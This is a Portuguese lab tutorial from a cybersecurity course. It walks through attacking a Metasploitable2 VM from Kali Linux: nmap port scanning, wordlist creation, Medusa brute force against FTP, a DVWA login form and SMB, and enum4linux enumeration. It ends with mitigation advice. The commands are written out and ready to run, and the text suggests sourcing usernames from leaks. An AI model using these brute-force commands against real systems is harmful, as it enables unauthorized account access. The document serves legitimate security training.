# CiberSant-Dio
Tutorial e Repositorio de imagens do curso de Cibersegurança  Santander-DIO
=============================================================================================================

ATAQUES A PROTAS ABERTAS

1 - Passo: Instale os programas necessarios - VirtualBox e crie nele as maquinas vituais Kali Linux, para ataque, e Metasplaitable2, para ser o alvo vulneravel).

*Kali Linux Login: kali
password: kali

*Metaspoitable Login: msfadmin
password:msfadmin

==============================================================================================================
2 - Passo: Configure ambas as maquinas(Ataque e Alvo) para rede Host-Only. Abras as maquinas e na maquina Alvo digite (ip a) para ver o endereço de ip da maquina alvo (192.168.56.102/24). Este sera o endereço usado na maquina de Ataque para fazer os ataques.

2.1 - Na maquina de ataque, teste a conexão entre as maquinas usando o comando:
ping -c 3 192.168.56.102

2.2 - Ainda na maquina de ataque, use o Nmap para escanear as portas mais comunmente abertas, digitando o comando a seguir:
nmap -sV -p 21,22,80,445,139 192.168.56.102

==============================================================================================================
3 - Passo: Agora que vimos que o serviço de ftp esta open vamos tentar logar nele usando o comando:
ftp 192.168.56.102

Obs: A conexão ira solicitar usuario e senha, digitando o usuario e senha conhecidos (msfadim e msfadmin) nos conseguiremos logar no serviço. Para sair digite: quit.

3.1 - Porem no mundo real nos não sabemos o usuario e senha do alvo, assim se faz necessario usar força bruta para descobrir estas informações.

3.2 - Para tal devemos construir ou copiar uma lista de usuarios comuns mais usados pelas pessoas. Uma boa fonte para esse nomes de usarios e obtida atravez de vazamentos. Para construir uma pequena lista de testes, digite o comando:
echo -e 'user\nmsfadmin\nadmin\nroot' > users.txt

3.2- Assim como comentado acima, o mesmo deve ser feito para senhas.Criando uma lista de senhas:
echo -e '123456\npassword\nqwerty\nmsfadmin' > pass.txt

===============================================================================================================
4 - Passo: Utilizando o Meduza para testar todas as combinaçoes de usuarios e senhas, digite:
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6

Obs: Na resposta, o usuario e senha corretos, quando testados pelo medusa apontam [SUCCESS]. Teste os resulatdos obtidos e voce conseguira logar no serviço fpt.

==============================================================================================================
ATAQUES A FORMULARIOS WEB

1 - Passo:No navegador de maquina de Ataque:
http://192.168.56.102/dvwa/login.php

Obs: Abra a ferramenta de desenvovedor (F12) e digite um usuario e senha aleatorio, na aba networking campo request, veja o que esta sendo requisitado por meio de http e a responta dada pelo servidor a essa requisição.

1.2 - Com base no observado acima, usaremos o Medusa para pulverizar os usuarios e senhas nos campos dos formulario com o seguinte comando: 
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http \ -m PAGE: '/dvwa/login.php' \ -m FORM: 'username=^USER^&password=^PASS^&Login=Login' \ -m 'FAIL=Login failed' -t 6

Obs: Teste os resultados com status SUCCESS para logar no formulario. Geralmente o primeiro Success do resultado e o login e senha valido.

==============================================================================================================
ATAQUES EM SERVIÇOS DISPONIBILIZADOS E COMPARTILHADOS

1 - Passo: Aqui o objetivo e atacar os serviços disponibilizados e mal configurados pelo adminstrador, dentro de uma empresa ou instiruição.

1.1 - Usando o enum4 para procurar falhas no SMB(Server Message Block).
enum4linux -a 192.168.56.102 | tee enum4_output.txt

Obs:Algumas vezez o Enum4 nos da alguns nomes de usuarios que podem ser usados para construção de uma wordlist.Para ler o arquivo gerado:
less enum4_output.txt

1.2 - Use a wordlist montada para fazer Brute Forçe com Medusa:
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M smbnt -t 2 -T 50

Obs:Para testar se o 'ACCOUNT FOUND' encontrado corresponde mesmo a senha do administrador voce pode fazer o login direto digitando abaixo e testando os resultados: smbclient -L //192.168.56.102 

==============================================================================================================
MANEIRAS DE MITIGAR OS ATAQUES ENSINADOS AQUI

*Deixe aberto somente portas de serviço essenciais.

*Educação e concientização constante dos colaboradores, afim de prepa-los para serem menos sussetiveis a engenharia social e outras tecnicas de cooptação por parte dos atacantes.

*Uso de um bom gerenciador de senhas, com senha fortes, nao repetitivas, e com autenticação em 2 fatores.

*Monitoramneto e Auditoria constantes da rede para bloqueio de IP's apos tentativas repetidas(05) de accesso sem sucesso e segmentação da rede para compartimentar acessos e informaçoes.

*Utilizar algum sistema de inteligente para analis de log's e comportamento anomalos na rede.


